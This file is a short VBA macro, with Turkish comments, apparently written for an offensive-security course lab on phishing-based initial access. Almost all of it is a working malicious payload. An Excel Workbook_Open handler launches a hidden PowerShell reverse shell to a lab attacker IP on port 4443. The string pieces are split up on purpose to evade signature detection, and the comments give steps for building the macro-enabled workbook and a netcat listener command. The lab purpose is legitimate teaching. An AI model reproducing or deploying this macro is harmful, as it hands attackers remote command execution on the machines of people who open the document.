' =====================================================================
'  ⚠️ NOT: Bu VBA makrosu, kurbanda MS Office OLSAYDI kullanılacak REFERANS'tır.
'  Bu labda kurbanda Office YOK → gerçek vektör LibreOffice: bkz. `libreoffice-macro.md`.
'  (İkisi de aynı MITRE: T1566.001 + T1204.002 + T1059.001. VBA parent = EXCEL.EXE,
'   LibreOffice parent = soffice.bin.)
'
'  Zararlı makro — SADECE izole lab kurban VM'inde (test/test) çalıştırılır.
'  Ders: Segurança Ofensiva (MCiber). Amaç: T1566.001 initial access'i
'  gösterip Blue Team ile yakalamak (Purple Team).
'
'  KURULUM: Excel > yeni çalışma kitabı > Alt+F11 (VBA editörü) >
'           soldaki "ThisWorkbook" nesnesine çift tıkla > bu kodu yapıştır >
'           .xlsm olarak kaydet (Excel Macro-Enabled Workbook).
'  Kurban dosyayı açıp "Enable Content" derse Workbook_Open tetiklenir.
'
'  ATTACKER = saldırgan Kali IP'si (kendi IP'ne göre değiştir): 192.168.4.155
'  PORT     = 4443 (ilk netcat shell). Kali'de dinle:  nc -lvnp 4443
' =====================================================================
Private Sub Workbook_Open()
    Dim s1 As String, s2 As String, s3 As String, s4 As String, s5 As String

    ' Obfuscation (T1027): tek satırlık PowerShell reverse shell, imza tabanlı
    ' tespiti zorlaştırmak için parçalara bölünmüş. IP de string olarak parçalanabilir.
    s1 = "powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -NoProfile -Command "
    s2 = "$c=New-Object System.Net.Sockets.TCPClient('19'+'2.168.4.155',4443);"
    s3 = "$s=$c.GetStream();[byte[]]$b=0..65535|%{0};"
    s4 = "while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);"
    s5 = "$r=(iex $d 2>&1|Out-String);$sb=([text.encoding]::ASCII).GetBytes($r+'PS> ');$s.Write($sb,0,$sb.Length);$s.Flush()}"

    Shell s1 & s2 & s3 & s4 & s5, vbHide
End Sub
